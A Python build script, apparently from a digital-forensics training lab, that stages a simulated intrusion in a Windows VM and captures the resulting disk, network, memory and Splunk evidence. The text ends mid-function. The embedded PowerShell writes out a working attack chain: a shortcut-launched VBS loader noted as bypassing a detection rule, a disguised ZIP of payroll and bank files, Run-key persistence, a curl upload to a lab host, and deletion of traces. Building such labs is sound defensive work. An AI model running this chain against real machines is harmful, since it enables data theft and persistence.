"""Build real-world Stage 0 (IR-00) raw forensic evidence from win10-22h2-base.

Produces genuine, non-mock artifacts stored in Tier 2 Warm (D:\\DFIR-Platform):
  1. D:\\DFIR-Platform\\evidence-vault\\IR-00\\IR00_finance_vol.E01   (256MB NTFS EnCase E01 w/ deleted disguised ZIP)
  2. D:\\DFIR-Platform\\evidence-vault\\IR-00\\IR00_kape_triage.zip   (Real KAPE Registry/Prefetch/LNK/EVTX triage)
  3. D:\\DFIR-Platform\\evidence-vault\\IR-00\\IR00_memory.dmp        (vmss2core -W8 RAM dump verified by Volatility 3)
  4. D:\\DFIR-Platform\\evidence-vault\\IR-00\\IR00_capture.pcap      (pktmon -> tshark PCAP w/ HTTP POST exfil + noise)
  5. D:\\DFIR-Platform\\evidence-vault\\IR-00\\IR00_splunk_events.jsonl (Real captured Windows Sysmon/Security + HTTP logs)
  6. D:\\DFIR-Platform\\golden-images\\IR-00\\ir00-wkstn01\\ir00-wkstn01.vmx (@post-incident standalone golden VM)
  7. Live Splunk index `case_ir_00` seeded with the real captured events.
"""
from __future__ import annotations

import datetime as dt
import hashlib
import http.server
import json
import os
from pathlib import Path
import shutil
import socketserver
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
import zipfile

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from lab.orchestrator import acquire, vm_manager
from lab.orchestrator.config_loader import Config
from lab.orchestrator.core import fingerprint, remove_tree, run
from lab.orchestrator.splunk_client import Splunk
from portal.backend.services import splunk_service

CASE_ID = "IR-00"
BUILD_VM_NAME = "ir00-build"
GOLDEN_VM_NAME = "ir00-wkstn01"
SNAPSHOT_NAME = "post-incident"
EXFIL_HOST = "10.10.10.1"
EXFIL_PORT = 8443
SPLUNK_INDEX = "case_ir_00"
FACTS_OUT = Path(os.environ.get("TEMP", tempfile.gettempdir())) / "manager" / "ir00-build" / "ir00_facts.json"

GUEST_SCENARIO_PS1 = r"""
$ErrorActionPreference = 'Stop'
Start-Transcript -Path 'C:\Windows\Temp\ir00_run.log' -Force | Out-Null
try {
$facts = [ordered]@{}
$facts.hostname = $env:COMPUTERNAME
$facts.username = "$env:USERDOMAIN\$env:USERNAME"
$facts.is_admin = [bool]([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
Write-Output "INFO: host=$($facts.hostname) user=$($facts.username) is_admin=$($facts.is_admin)"
$facts.scenario_start_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')

$ipv4 = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -like '10.10.10.*' } | Select-Object -First 1).IPAddress
$facts.guest_ip = $ipv4

# 1. Create and mount 256MB fixed NTFS VHD as E:\ (FINANCE_VOL)
$vhd = 'C:\Windows\Temp\finvol.vhd'
if (Test-Path $vhd) {
    $detach = "select vdisk file=$vhd`r`ndetach vdisk`r`n"
    $detach | diskpart | Out-Null
    Remove-Item $vhd -Force -ErrorAction SilentlyContinue
}
$dpCreate = @"
create vdisk file=$vhd maximum=256 type=fixed
select vdisk file=$vhd
attach vdisk
create partition primary
format fs=ntfs quick label=FINANCE_VOL
assign letter=E
"@
$dpOut = $dpCreate | diskpart 2>&1 | Out-String
Write-Output $dpOut
Start-Sleep -Seconds 2
if (-not (Test-Path 'E:\')) { throw "Failed to mount E:\ via diskpart" }

New-Item -ItemType Directory -Force -Path 'E:\Finance', 'E:\Finance\Archive', 'E:\Temp', 'C:\ProgramData\ITOps', 'C:\Users\Public\Documents' | Out-Null

# Realistic corporate finance files on E:\Finance
@"
FY2026 Annual Operating Budget (Draft v2)
Department: Corporate Finance
Owner: jkim@ssukgat.local
Q1 Allocated: 145,000,000 KRW
Q2 Allocated: 152,000,000 KRW
Q3 Allocated: 149,500,000 KRW
Q4 Projected: 168,000,000 KRW
"@ | Set-Content -LiteralPath 'E:\Finance\2026_Annual_Budget_Draft.txt' -Encoding UTF8

@"
Q3 Internal Audit Summary
- Petty cash reconciliation completed with zero variance.
- Approved IT asset audit scheduled under ticket CHG-2026-0412.
- All quarterly tax filings archived in E:\Finance\Archive.
"@ | Set-Content -LiteralPath 'E:\Finance\Q3_Internal_Audit_Notes.txt' -Encoding UTF8

@"
emp_id,name,department,base_salary_krw,bonus_krw,bank_code,account_masked
EMP-101,Kim Jisoo,Finance,6200000,900000,KB,110-***-4412
EMP-102,Lee Minho,Finance,5800000,750000,SHINHAN,110-***-8821
EMP-103,Park Soyeon,Accounting,5400000,600000,WOORI,1002-***-1934
EMP-104,Choi Hyunwoo,Treasury,6900000,1100000,HANA,219-***-7703
EMP-105,Jung Yuna,Payroll,5100000,500000,KB,409-***-3391
EMP-106,Kang Taehyun,Executive,9800000,2500000,SHINHAN,110-***-0049
"@ | Set-Content -LiteralPath 'E:\Finance\Q4_Payroll_Confidential.csv' -Encoding UTF8

@"
CONFIDENTIAL — VENDOR SETTLEMENT ACCOUNTS (2026-Q4)
Vendor-01 | Hanbit Logistics Co.  | Bank: Shinhan | Acct: 140-012-884120 | Limit: 80M KRW
Vendor-02 | GreenLeaf Cloud KR    | Bank: KB      | Acct: 458-01-0449210 | Limit: 120M KRW
Vendor-03 | Seoul DataCenter Inc. | Bank: Woori   | Acct: 1005-803-22910 | Limit: 95M KRW
"@ | Set-Content -LiteralPath 'E:\Finance\Vendor_Bank_Accounts.txt' -Encoding UTF8

@"
emp_id,name,leave_type,start_date,end_date,status
EMP-101,Kim Jisoo,Annual,2026-12-24,2026-12-26,Approved
EMP-103,Park Soyeon,Annual,2026-12-29,2026-12-30,Approved
"@ | Set-Content -LiteralPath 'E:\Finance\HR_Leave_Schedule_2026.csv' -Encoding UTF8

@"
IT Maintenance Notice (CHG-2026-0412)
Approved endpoint asset check runs via C:\ProgramData\ITOps\asset-audit.ps1
and submits telemetry to http://10.10.10.1:8443/telemetry/heartbeat.
"@ | Set-Content -LiteralPath 'E:\Finance\IT_Maintenance_Notice.txt' -Encoding UTF8

# 2. Start built-in Windows Packet Monitor (pktmon) on TCP 8443
$prevEap = $ErrorActionPreference
$ErrorActionPreference = 'Continue'
& pktmon.exe stop 2>&1 | Out-Null
& pktmon.exe filter remove 2>&1 | Out-Null
& pktmon.exe filter add ExfilHTTP -t TCP -p 8443 2>&1 | Out-Null
Remove-Item 'C:\Windows\Temp\ir00_net.etl', 'C:\Windows\Temp\ir00_net.pcapng' -Force -ErrorAction SilentlyContinue
& pktmon.exe start --capture --pkt-size 0 --comp nics --file-name C:\Windows\Temp\ir00_net.etl 2>&1 | Out-Null
$ErrorActionPreference = $prevEap
Start-Sleep -Seconds 2

# 3. Normal Office Activity + Red Herrings
$facts.noise_start_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
$ErrorActionPreference = 'Continue'
& curl.exe -s -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0" "http://10.10.10.1:8443/health" | Out-Null
& curl.exe -s -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0" "http://10.10.10.1:8443/updates/check?channel=stable" | Out-Null
$ErrorActionPreference = 'Stop'

# Red Herring 1: Approved IT Ops PowerShell asset audit script + benign HTTP POST heartbeat
@'
$payload = @{
  ticket = "CHG-2026-0412"
  host = $env:COMPUTERNAME
  os = "Windows 10 Enterprise 22H2"
  disk_free_gb = [math]::Round((Get-PSDrive C).Free / 1GB, 2)
} | ConvertTo-Json -Compress
& curl.exe -s -X POST -A "ITOps-AssetAgent/2.1" -H "Content-Type: application/json" -d $payload "http://10.10.10.1:8443/telemetry/heartbeat" | Out-Null
'@ | Set-Content -LiteralPath 'C:\ProgramData\ITOps\asset-audit.ps1' -Encoding UTF8

$ErrorActionPreference = 'Continue'
& powershell.exe -NoProfile -ExecutionPolicy Bypass -File 'C:\ProgramData\ITOps\asset-audit.ps1' | Out-Null

# Red Herring 2: Approved scheduled task (uses PowerShell + benign script, intentionally NOT malicious)
& schtasks.exe /Create /TN "ITOps-WeeklyAssetAudit" /TR "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -NoProfile -File C:\ProgramData\ITOps\asset-audit.ps1" /SC WEEKLY /ST 03:00 /F 2>&1 | Out-Null
$ErrorActionPreference = 'Stop'

# Red Herring 3: Legitimate office ZIP backup on E:\Finance\Archive
Compress-Archive -Path 'E:\Finance\Q3_Internal_Audit_Notes.txt', 'E:\Finance\2026_Annual_Budget_Draft.txt' -DestinationPath 'E:\Finance\Archive\Q3_Audit_Backup.zip' -Force

# Additional normal desktop commands
& cmd.exe /c "hostname && ver" | Out-Null
Get-Content 'E:\Finance\IT_Maintenance_Notice.txt' | Out-Null
Start-Sleep -Seconds 3

# 4. Harmless 4-Stage Incident Simulation (Bypasses all starter rules intentionally)
$facts.attack_start_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')

$vbsPath = 'C:\Users\dfiradmin\Downloads\Q4_Invoice_Review_2026.vbs'
$lnkPath = 'C:\Users\dfiradmin\Downloads\Q4_Invoice_Review_2026.lnk'
$stage2Path = 'C:\Users\Public\Documents\winupdate_sync.cmd'
$monitorPath = 'C:\Users\Public\Documents\sync_monitor.cmd'
$stagedFile = 'E:\Temp\thumb_cache_04.jpg'
$reconTmp = 'C:\Users\Public\Documents\sys_chk.tmp'

# Stage 2 batch script (Discovery + Disguised ZIP Staging + Registry Persistence + Small HTTP POST Exfil)
@"
@echo off
whoami /all > "$reconTmp"
ipconfig /all >> "$reconTmp"
net user >> "$reconTmp"
tar.exe -a -cf "E:\Temp\thumb_cache_04.zip" -C "E:\Finance" Q4_Payroll_Confidential.csv Vendor_Bank_Accounts.txt -C "C:\Users\Public\Documents" sys_chk.tmp
move /Y "E:\Temp\thumb_cache_04.zip" "$stagedFile" >nul
reg.exe add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "OneDriveHealthSync" /t REG_SZ /d "C:\Windows\System32\cmd.exe /c $monitorPath" /f >nul
curl.exe -s -X POST -A "Mozilla/5.0 (SsukgatSync/1.4)" -H "Content-Type: application/octet-stream" --data-binary "@$stagedFile" "http://10.10.10.1:8443/upload/sync?id=fin04" >nul
"@ | Set-Content -LiteralPath $stage2Path -Encoding ASCII

# Harmless sleeping background persistence helper (stays alive in RAM for Volatility 3)
@"
@echo off
:loop
ping -n 45 127.0.0.1 >nul
goto loop
"@ | Set-Content -LiteralPath $monitorPath -Encoding ASCII

# Stage 1 VBS loader (bypasses DFIR-WIN-T1059.001 PowerShell-only rule)
@"
Set sh = CreateObject("WScript.Shell")
sh.Run "cmd.exe /c C:\Users\Public\Documents\winupdate_sync.cmd", 0, True
"@ | Set-Content -LiteralPath $vbsPath -Encoding ASCII

# Create authentic Windows .lnk shortcut in Downloads for LinkParser
$ws = New-Object -ComObject WScript.Shell
$sc = $ws.CreateShortcut($lnkPath)
$sc.TargetPath = 'C:\Windows\System32\wscript.exe'
$sc.Arguments = '//B "C:\Users\dfiradmin\Downloads\Q4_Invoice_Review_2026.vbs"'
$sc.WorkingDirectory = 'C:\Users\dfiradmin\Downloads'
$sc.Description = 'Q4 Vendor Invoice Review Document'
$sc.Save()

# Execute Stage 1 via wscript.exe (generates Sysmon ID 1, Prefetch WSCRIPT/TAR/CURL/REG, Sysmon ID 11/13/3)
$proc = Start-Process -FilePath 'C:\Windows\System32\wscript.exe' -ArgumentList '//B', $vbsPath -Wait -PassThru
$facts.loader_exit_code = $proc.ExitCode
$facts.exfil_done_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')

# Launch persistent background beacon process so it is live in RAM for Volatility 3 & live VM
$monProc = Start-Process -FilePath 'C:\Windows\System32\cmd.exe' -ArgumentList '/c', $monitorPath -WindowStyle Hidden -PassThru
Start-Sleep -Seconds 2
$facts.monitor_pid = $monProc.Id
$facts.monitor_cmdline = (Get-CimInstance Win32_Process -Filter "ProcessId=$($monProc.Id)").CommandLine

# Record exact pre-delete hash & magic bytes of disguised staging archive E:\Temp\thumb_cache_04.jpg
if (-not (Test-Path $stagedFile)) { throw "Staged file missing: $stagedFile" }
$stagedItem = Get-Item -LiteralPath $stagedFile
$facts.staged_file_path = $stagedFile
$facts.staged_file_size = $stagedItem.Length
$facts.staged_file_sha256 = (Get-FileHash -LiteralPath $stagedFile -Algorithm SHA256).Hash.ToLowerInvariant()
$facts.staged_file_md5 = (Get-FileHash -LiteralPath $stagedFile -Algorithm MD5).Hash.ToLowerInvariant()
$hdr = [System.IO.File]::ReadAllBytes($stagedFile)[0..3]
$facts.staged_file_magic_hex = ($hdr | ForEach-Object { $_.ToString('X2') }) -join ' '

# Verify HKCU Run persistence exists
$facts.persistence_key = 'HKCU\Software\Microsoft\Windows\CurrentVersion\Run'
$facts.persistence_value_name = 'OneDriveHealthSync'
$facts.persistence_value_data = (Get-ItemProperty -LiteralPath 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'OneDriveHealthSync').OneDriveHealthSync

# 5. Anti-Forensics: Disable VHD TRIM so deleted NTFS clusters stay intact for FTK Imager/Autopsy/HxD recovery
& fsutil.exe behavior set DisableDeleteNotify 1 | Out-Null
Remove-Item -LiteralPath $stagedFile -Force
Remove-Item -LiteralPath $reconTmp -Force
Remove-Item -LiteralPath $vbsPath -Force
$facts.cleanup_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')

# More normal HTTP traffic after incident
Start-Sleep -Seconds 2
& curl.exe -s -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0" "http://10.10.10.1:8443/health" | Out-Null
& curl.exe -s -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/131.0" "http://10.10.10.1:8443/updates/check?channel=stable" | Out-Null
Start-Sleep -Seconds 3

# 6. Stop pktmon & convert to pcapng
$ErrorActionPreference = 'Continue'
& pktmon.exe stop 2>&1 | Out-Null
& pktmon.exe etl2pcap C:\Windows\Temp\ir00_net.etl --out C:\Windows\Temp\ir00_net.pcapng 2>&1 | Out-Null
$ErrorActionPreference = 'Stop'

# 7. Flush & cleanly detach VHD so NTFS $MFT is 100% consistent for E01 imaging
$dpDetach = @"
select vdisk file=$vhd
detach vdisk
"@
$dpDetach | diskpart | Out-Null
Start-Sleep -Seconds 2

# Wait for Splunk UF to flush Sysmon & Security events to dfir-splunk
Start-Sleep -Seconds 15
$facts.scenario_end_utc = (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')

$facts | ConvertTo-Json -Depth 5 | Set-Content -LiteralPath 'C:\Windows\Temp\ir00_guest_facts.json' -Encoding UTF8
Write-Output "GUEST_SCENARIO_OK"
} catch {
    Write-Output "GUEST_ERROR: $($_.Exception.Message) at $($_.InvocationInfo.PositionMessage)"
    throw
} finally {
    Stop-Transcript -ErrorAction SilentlyContinue | Out-Null
}
"""

GUEST_POST_ATTACH_PS1 = r"""
$ErrorActionPreference = 'Stop'
Remove-Item 'C:\Windows\Temp\finvol.vhd', 'C:\Windows\Temp\ir00_net.etl', 'C:\Windows\Temp\ir00_net.pcapng', 'C:\Windows\Temp\ir00_guest_facts.json', 'C:\Windows\Temp\ir00_run.ps1', 'C:\Windows\Temp\ir00_run.log' -Force -ErrorAction SilentlyContinue
Write-Output "GUEST_CLEANUP_OK"
"""


def read_win10_creds(cfg: Config) -> tuple[str, str]:
    cred_file = cfg.location("warm", "base_templates") / "LOCAL_CREDENTIALS.txt"
    for line in cred_file.read_text(encoding="utf-8-sig").splitlines():
        parts = line.strip().split()
        if len(parts) >= 3 and parts[0] == "win10-22h2-base":
            return parts[1], parts[2]
    raise RuntimeError("win10-22h2-base credentials not found in LOCAL_CREDENTIALS.txt")


class ExfilReceiver:
    def __init__(self, host: str, port: int):
        self.host = host
        self.port = port
        self.logs: list[dict] = []
        self.uploaded_bytes: bytes | None = None
        self.lock = threading.Lock()
        self.server: socketserver.TCPServer | None = None
        self.thread: threading.Thread | None = None

    def start(self):
        receiver = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                pass

            def _record(self, method: str, body: bytes):
                now = dt.datetime.now(dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%fZ")
                parsed = urllib.parse.urlsplit(self.path)
                entry = {
                    "timestamp_utc": now,
                    "src_ip": self.client_address[0],
                    "dest_ip": receiver.host,
                    "dest_port": receiver.port,
                    "method": method,
                    "uri": self.path,
                    "uri_path": parsed.path,
                    "uri_query": parsed.query,
                    "user_agent": self.headers.get("User-Agent", ""),
                    "content_type": self.headers.get("Content-Type", ""),
                    "bytes_in": len(body),
                    "payload_sha256": hashlib.sha256(body).hexdigest() if body else "",
                    "status": 200,
                }
                with receiver.lock:
                    receiver.logs.append(entry)
                    if parsed.path == "/upload/sync" and body:
                        receiver.uploaded_bytes = body

            def do_GET(self):
                self._record("GET", b"")
                resp = b'{"status":"ok"}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(resp)))
                self.end_headers()
                self.wfile.write(resp)

            def do_POST(self):
                length = int(self.headers.get("Content-Length", "0") or "0")
                body = self.rfile.read(length) if length > 0 else b""
                self._record("POST", body)
                resp = b'{"accepted":true}'
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(resp)))
                self.end_headers()
                self.wfile.write(resp)

        class ReusableTCPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
            allow_reuse_address = True
            daemon_threads = True

        self.server = ReusableTCPServer((self.host, self.port), Handler)
        self.thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        self.thread.start()

    def stop(self):
        if self.server:
            self.server.shutdown()
            self.server.server_close()


def vmrun_guest(cfg: Config, user: str, password: str, *args: str, timeout: int = 300) -> str:
    return vm_manager.vmrun(cfg, "-gu", user, "-gp", password, *args, timeout=timeout, sensitive=True)


def wait_guest_ready(cfg: Config, vmx: Path, user: str, password: str, max_wait: int = 180):
    deadline = time.time() + max_wait
    last_err = ""
    while time.time() < deadline:
        try:
            vmrun_guest(cfg, user, password, "fileExistsInGuest", str(vmx), r"C:\Windows\System32\cmd.exe", timeout=30)
            return
        except Exception as exc:
            last_err = str(exc)
            time.sleep(5)
    raise RuntimeError(f"Guest VMware Tools did not become ready within {max_wait}s: {last_err}")


def to_wsl_path(win_path: Path) -> str:
    s = str(win_path.resolve())
    drive = s[0].lower()
    rest = s[2:].replace("\\", "/")
    return f"/mnt/{drive}{rest}"


def build_e01_and_verify(vhd_path: Path, out_e01_prefix: Path, expected_sha256: str) -> dict:
    raw_path = vhd_path.with_suffix(".raw")
    vhd_size = vhd_path.stat().st_size
    # Fixed VHD has a 512-byte Connectix footer at EOF; strip it for pure raw disk image
    raw_size = vhd_size - 512
    with vhd_path.open("rb") as src, raw_path.open("wb") as dst:
        remaining = raw_size
        while remaining > 0:
            chunk = src.read(min(4 * 1024 * 1024, remaining))
            if not chunk:
                break
            dst.write(chunk)
            remaining -= len(chunk)

    e01_file = out_e01_prefix.with_suffix(".E01")
    if e01_file.exists():
        e01_file.unlink()

    wsl_raw = to_wsl_path(raw_path)
    wsl_prefix = to_wsl_path(out_e01_prefix)
    cmd = (
        f'ewfacquire -u -q -t "{wsl_prefix}" -c fast -f encase6 -S 0 '
        f'-C "{CASE_ID}" -D "WKSTN-FIN-04 Finance Volume E:" -E "ev-001" -e "dfiradmin" -N "IR-00 Stage 0 Finance Volume" '
        f'"{wsl_raw}"'
    )
    run(["wsl", "-d", "Ubuntu", "--", "bash", "-lc", cmd], timeout=300)
    if not e01_file.is_file():
        raise RuntimeError(f"ewfacquire did not create {e01_file}")

    info_out = run(["wsl", "-d", "Ubuntu", "--", "bash", "-lc", f'ewfinfo "{to_wsl_path(e01_file)}"'], timeout=60)
    # Detect exact NTFS partition start sector directly from the shipping .E01 via mmls -i ewf
    wsl_e01 = to_wsl_path(e01_file)
    part_offset = 128
    try:
        mmls_out = run(["wsl", "-d", "Ubuntu", "--", "mmls", "-i", "ewf", wsl_e01], timeout=60)
        for line in mmls_out.splitlines():
            if "NTFS" in line or "0x07" in line:
                cols = line.split()
                for col in cols[2:4]:
                    if col.isdigit() and int(col) > 0:
                        part_offset = int(col)
                        break
                break
    except Exception:
        pass
    fls_out = run(["wsl", "-d", "Ubuntu", "--", "fls", "-i", "ewf", "-o", str(part_offset), "-r", "-p", wsl_e01], timeout=60)
    deleted_inode = None
    for line in fls_out.splitlines():
        if "thumb_cache_04.jpg" in line and "*" in line:
            parts = line.split()
            for tok in parts:
                if tok.endswith(":") and tok[:-1].split("-")[0].isdigit():
                    deleted_inode = tok[:-1]
                    break
            if deleted_inode:
                break
    if not deleted_inode:
        raise RuntimeError(f"Could not find deleted thumb_cache_04.jpg at offset {part_offset}!\nfls output:\n{fls_out}")

    recovered = raw_path.parent / "recovered_thumb_cache_04.jpg"
    run(["wsl", "-d", "Ubuntu", "--", "bash", "-lc", f'icat -i ewf -o {part_offset} "{wsl_e01}" {deleted_inode} > "{to_wsl_path(recovered)}"'], timeout=60)
    rec_fp = fingerprint(recovered)
    rec_magic = recovered.read_bytes()[:4].hex(" ").upper()
    if rec_fp["sha256"] != expected_sha256:
        raise RuntimeError(f"Recovered file SHA256 mismatch: {rec_fp['sha256']} != {expected_sha256}")
    with zipfile.ZipFile(recovered) as zf:
        zip_members = zf.namelist()

    raw_path.unlink(missing_ok=True)
    recovered.unlink(missing_ok=True)
    return {
        "e01_path": str(e01_file),
        "deleted_inode": deleted_inode,
        "recovered_sha256": rec_fp["sha256"],
        "recovered_size": rec_fp["size_bytes"],
        "recovered_magic_hex": rec_magic,
        "zip_members": zip_members,
        "ewfinfo_excerpt": "\n".join(info_out.splitlines()[:25]),
    }


def build_pcap_and_verify(cfg: Config, pcapng_path: Path, out_pcap: Path) -> dict:
    tshark = cfg.tool("tshark_exe", "tshark", names=("tshark.exe",))
    run([tshark, "-F", "pcap", "-r", str(pcapng_path), "-w", str(out_pcap)], timeout=120)
    if not out_pcap.is_file() or out_pcap.stat().st_size == 0:
        raise RuntimeError(f"tshark failed to produce {out_pcap}")
    summary = run(
        [tshark, "-r", str(out_pcap), "-Y", "http.request", "-T", "fields",
         "-e", "frame.number", "-e", "ip.src", "-e", "ip.dst", "-e", "tcp.dstport",
         "-e", "http.request.method", "-e", "http.request.uri", "-e", "http.user_agent"],
        timeout=60,
    )
    if "/upload/sync?id=fin04" not in summary:
        raise RuntimeError(f"Exfil HTTP POST not found in PCAP!\nHTTP requests:\n{summary}")
    return {
        "pcap_path": str(out_pcap),
        "http_requests": [line for line in summary.splitlines() if line.strip()],
    }


def collect_kape_from_guest(cfg: Config, vmx: Path, user: str, password: str, out_zip: Path) -> dict:
    kape_dir = Path(cfg.tool("kape_exe", "kape", names=("kape.exe",))).parent
    # Stage a lightweight KAPE bundle zip (kape.exe + required Targets only) to copy quickly to guest
    with tempfile.TemporaryDirectory() as tmp:
        bundle_zip = Path(tmp) / "kape_bundle.zip"
        keep_files = [
            "kape.exe",
            "Targets/Windows/Prefetch.tkape",
            "Targets/Windows/LNKFilesAndJumpLists.tkape",
            "Targets/Windows/RegistryHives.tkape",
            "Targets/Windows/RegistryHivesSystem.tkape",
            "Targets/Windows/RegistryHivesUser.tkape",
            "Targets/Windows/EventLogs.tkape",
            "Targets/Windows/EventLogs-RDP.tkape",
            "Targets/Windows/PowerShellConsole.tkape",
        ]
        with zipfile.ZipFile(bundle_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            for rel in keep_files:
                src = kape_dir / rel
                if src.is_file():
                    zf.write(src, rel)
        vmrun_guest(cfg, user, password, "copyFileFromHostToGuest", str(vmx), str(bundle_zip), r"C:\Windows\Temp\kape_bundle.zip", timeout=120)

    kape_ps = r"""
$ErrorActionPreference = 'Stop'
Remove-Item 'C:\Windows\Temp\kape_run', 'C:\Windows\Temp\kape_out', 'C:\Windows\Temp\IR00_kape_triage.zip' -Recurse -Force -ErrorAction SilentlyContinue
Expand-Archive -LiteralPath 'C:\Windows\Temp\kape_bundle.zip' -DestinationPath 'C:\Windows\Temp\kape_run' -Force
& 'C:\Windows\Temp\kape_run\kape.exe' --tsource C: --tdest C:\Windows\Temp\kape_out --target Prefetch,LNKFilesAndJumpLists,RegistryHives,EventLogs --zv false | Out-Null
Compress-Archive -Path 'C:\Windows\Temp\kape_out\*' -DestinationPath 'C:\Windows\Temp\IR00_kape_triage.zip' -Force
Write-Output "KAPE_GUEST_OK"
"""
    with tempfile.NamedTemporaryFile("w", suffix=".ps1", delete=False, encoding="utf-8") as tf:
        tf.write(kape_ps)
        ps_local = Path(tf.name)
    try:
        vmrun_guest(cfg, user, password, "copyFileFromHostToGuest", str(vmx), str(ps_local), r"C:\Windows\Temp\run_kape.ps1", timeout=60)
        vmrun_guest(
            cfg, user, password, "runProgramInGuest", str(vmx),
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", r"C:\Windows\Temp\run_kape.ps1",
            timeout=600,
        )
        vmrun_guest(cfg, user, password, "copyFileFromGuestToHost", str(vmx), r"C:\Windows\Temp\IR00_kape_triage.zip", str(out_zip), timeout=300)
    finally:
        ps_local.unlink(missing_ok=True)

    if not out_zip.is_file() or out_zip.stat().st_size == 0:
        raise RuntimeError("KAPE triage zip missing or empty")
    with zipfile.ZipFile(out_zip) as zf:
        names = zf.namelist()
    return {"kape_zip": str(out_zip), "entry_count": len(names), "sample_entries": names[:20]}


def extract_evtx_field(raw: str, key: str) -> str:
    for line in raw.splitlines():
        if line.strip().startswith(f"{key}="):
            return line.split("=", 1)[1].strip()
        if line.strip().startswith(f"{key}:"):
            return line.split(":", 1)[1].strip()
    return ""


def build_and_seed_splunk_case(cfg: Config, guest_facts: dict, http_logs: list[dict], out_jsonl: Path) -> dict:
    sp = Splunk(cfg)
    host_name = guest_facts["hostname"]
    # Pull REAL Windows Sysmon + Security events shipped by win10-22h2-base during the scenario window
    start_dt = dt.datetime.fromisoformat(guest_facts["scenario_start_utc"].replace("Z", "+00:00")) - dt.timedelta(seconds=30)
    end_dt = dt.datetime.fromisoformat(guest_facts["scenario_end_utc"].replace("Z", "+00:00")) + dt.timedelta(seconds=60)
    earliest_epoch = str(int(start_dt.timestamp()))
    latest_epoch = str(int(end_dt.timestamp()))

    raw_rows = list(sp.search(
        f'search (index=main OR index=windows) host="{host_name}" | sort 0 _time',
        earliest_epoch,
        latest_epoch,
    ))

    events: list[dict] = []
    malicious_det01_uids: list[str] = []
    malicious_det02_uids: list[str] = []
    red_herring_uids: list[str] = []

    seq = 1
    seen_sigs = set()
    for row in raw_rows:
        raw_text = str(row.get("_raw", ""))
        eid = str(row.get("EventCode") or row.get("EventID") or extract_evtx_field(raw_text, "EventCode") or "")
        if eid not in {"1", "3", "11", "13", "4688", "4698"}:
            continue
        image = str(row.get("Image") or row.get("New_Process_Name") or extract_evtx_field(raw_text, "Image") or "")
        parent = str(row.get("ParentImage") or row.get("Creator_Process_Name") or extract_evtx_field(raw_text, "ParentImage") or "")
        cmdline = str(row.get("CommandLine") or row.get("Process_Command_Line") or extract_evtx_field(raw_text, "CommandLine") or "")
        user = str(row.get("User") or row.get("Account_Name") or extract_evtx_field(raw_text, "User") or "")
        target_obj = str(row.get("TargetObject") or extract_evtx_field(raw_text, "TargetObject") or "")
        details = str(row.get("Details") or extract_evtx_field(raw_text, "Details") or "")
        target_file = str(row.get("TargetFilename") or extract_evtx_field(raw_text, "TargetFilename") or "")
        dest_ip = str(row.get("DestinationIp") or extract_evtx_field(raw_text, "DestinationIp") or "")
        dest_port = str(row.get("DestinationPort") or extract_evtx_field(raw_text, "DestinationPort") or "")

        # Filter out our own build harness commands (pktmon, diskpart, ir00_run.ps1, kape) so case stays realistic!
        combined_lower = f"{image} {parent} {cmdline} {target_obj} {target_file}".lower()
        if any(skip in combined_lower for skip in ("pktmon", "diskpart", "ir00_run.ps1", "ir00_net", "finvol.vhd", "kape", "ir00_guest_facts", "vmtoolsd")):
            continue

        # Normalize _time to ISO UTC
        t_raw = str(row.get("_time", ""))
        try:
            t_norm = t_raw.replace(" GMT", "+00:00").replace(" UTC", "+00:00")
            t_epoch = dt.datetime.fromisoformat(t_norm).timestamp()
            t_iso = dt.datetime.fromtimestamp(t_epoch, tz=dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")
        except Exception:
            t_epoch = start_dt.timestamp() + seq
            t_iso = dt.datetime.fromtimestamp(t_epoch, tz=dt.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

        sig = (eid, image.lower(), cmdline.lower(), target_obj.lower(), target_file.lower(), dest_ip, dest_port)
        if sig in seen_sigs:
            continue
        seen_sigs.add(sig)

        uid = f"ir00-ev-{seq:04d}"
        seq += 1

        # Classify real events cleanly for ground_truth TP/FP grading (never exposed in public fields!)
        if eid == "1" and "wscript.exe" in image.lower() and "q4_invoice_review_2026.vbs" in cmdline.lower():
            malicious_det01_uids.append(uid)
        elif eid == "1" and "tar.exe" in image.lower() and "thumb_cache_04" in cmdline.lower():
            malicious_det01_uids.append(uid)
        elif eid == "13" and "onedrivehealthsync" in target_obj.lower():
            malicious_det01_uids.append(uid)
        elif eid == "1" and "curl.exe" in image.lower() and "/upload/sync" in cmdline.lower():
            malicious_det02_uids.append(uid)
        elif ("asset-audit.ps1" in combined_lower or "itops-weeklyassetaudit" in combined_lower or "q3_audit_backup.zip" in combined_lower):
            red_herring_uids.append(uid)

        sourcetype = "ir00:sysmon" if eid in {"1", "3", "11", "13"} else "ir00:security"
        rec = {
